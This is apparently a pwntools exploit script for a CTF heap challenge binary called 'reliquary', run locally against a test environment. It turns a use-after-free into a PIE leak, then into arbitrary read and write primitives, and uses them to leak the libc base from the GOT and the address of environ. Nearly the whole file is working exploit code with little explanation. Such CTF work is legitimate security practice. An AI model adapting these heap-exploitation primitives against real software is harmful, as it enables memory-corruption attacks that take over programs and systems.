from pwn import *
context.log_level='error'
context.arch='amd64'
LD='/home/thinh/ctf/bypassctf/scratch/92/testenv/ld-linux-x86-64.so.2'
LIBDIR='/home/thinh/ctf/bypassctf/scratch/92/testenv'
BIN='/home/thinh/ctf/bypassctf/scratch/92/testenv/reliquary'
MENU=b'\n[1]forge [2]inspect [3]reforge [4]discard [5]leave\n> '

libc_elf=ELF('/home/thinh/ctf/bypassctf/scratch/92/reliquary/libc.so.6')
p=process([LD,'--library-path',LIBDIR,BIN])

def menu(): p.recvuntil(MENU)
def forge(idx_len, data):
    p.send(b'1\n'); p.recvuntil(b'length (max 48): '); p.send(f'{idx_len}\n'.encode())
    p.recvuntil(b'relic bytes: '); p.send(data)
    p.recvuntil(b'forged relic #')
    line=p.recvuntil(b'\n', drop=True); menu()
    return int(line)
def discard(i):
    p.send(b'4\n'); p.recvuntil(b'which: '); p.send(f'{i}\n'.encode()); p.recvuntil(b'discarded\n'); menu()
def inspect_raw(i,L):
    p.send(b'2\n'); p.recvuntil(b'which: '); p.send(f'{i}\n'.encode()); d=p.recvn(L); nl=p.recvn(1); menu(); return d
def reforge_raw(i,data):
    p.send(b'3\n'); p.recvuntil(b'which: '); p.send(f'{i}\n'.encode()); p.recvuntil(b'new bytes: '); p.send(data); p.recvuntil(b'reforged\n'); menu()

menu()
# base setup
forge(48, b'A'*48)   # relic 0: S0=pool0, D0=pool1
discard(0)           # UAF
# forge relic 1 len 48, send 1 byte only
p.send(b'1\n'); p.recvuntil(b'length (max 48): '); p.send(b'48\n'); p.recvuntil(b'relic bytes: '); p.send(b'B')
p.recvuntil(b'forged relic #1\n'); menu()
leak=inspect_raw(0,48)
s0=u64(leak[0x10:0x18]); pie=s0-0x40e0
print('S0',hex(s0),'PIE',hex(pie))
# confirm maps
maps=open(f'/proc/{p.pid}/maps').read()
for l in maps.splitlines():
    if 'testenv/reliquary' in l: print('MAP',l)
assert pie==int([l.split('-')[0] for l in maps.splitlines() if 'testenv/reliquary' in l][0],16)

def set_fake(L,P):
    reforge_raw(1, p64(0)+p64(L)+p64(P)+p64(0)*3)
def arb_read(P,L):
    set_fake(L,P)
    return inspect_raw(0,L)
def arb_write(P,data):
    set_fake(len(data),P)
    reforge_raw(0,data)

# arb read GOT write
wgot=arb_read(pie+0x3f90,8)
print('write@got', hex(u64(wgot)))
# arb write test at pie+0x6000
scratch=pie+0x6000
test=b'HELLO_WORLD_1234'
arb_write(scratch,test)
back=arb_read(scratch,len(test))
print('write/read back:', back)
assert back==test
# leak libc via got
libc_base=u64(wgot)-libc_elf.symbols['write']
print('libc base',hex(libc_base))
# verify maps libc
for l in maps.splitlines():
    if 'libc.so.6' in l: print('LIBMAP',l)
# read environ
env=u64(arb_read(libc_base+libc_elf.symbols['environ'],8))
print('environ',hex(env))
p.close()
